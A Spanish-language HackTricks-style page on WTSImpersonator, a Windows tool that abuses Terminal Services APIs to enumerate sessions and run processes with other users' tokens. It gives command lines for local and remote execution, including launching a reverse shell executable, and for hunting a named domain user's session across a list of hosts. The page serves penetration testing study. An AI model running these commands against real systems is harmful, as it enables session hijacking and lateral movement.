# <span class="translation-source-anchor" id="wts-impersonator"></span>Suplantador de WTS

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, de Omri Baso, utiliza las API de Windows Terminal Services expuestas a través de la canalización con nombre RPC `\\pipe\LSM_API_service` para enumerar las sesiones iniciadas y ejecutar un proceso con el token de un usuario seleccionado. Admite la enumeración y ejecución local, así como flujos de trabajo remotos basados en servicios.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Funcionalidad principal

Su flujo de ejecución local utiliza la siguiente secuencia de API:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Módulos y uso

- **Enumerar usuarios:** La herramienta puede enumerar sesiones en un host local o remoto.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - De forma remota, especifica una dirección IP o un nombre de host:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Ejecutar comandos:** Los módulos `exec` y `exec-remote` necesitan ejecutarse en el contexto de un servicio. Microsoft documenta que `WTSQueryUserToken` requiere que el proceso que la llama se ejecute como `LocalSystem` con el privilegio `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Ejecución local de comandos:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec puede iniciar un símbolo del sistema como `LocalSystem` para realizar pruebas:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Ejecución remota de comandos:** El modo remoto crea un servicio en el destino mediante un flujo de trabajo similar al de PsExec y, por lo tanto, requiere permisos para instalar e iniciar ese servicio.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Búsqueda de usuarios:** El módulo `user-hunter` busca en una lista de hosts la sesión de un usuario especificado e intenta ejecutar el programa proporcionado en ese contexto.<sup>[[1]](#references)</sup>
  - Ejemplo de uso:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: función `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
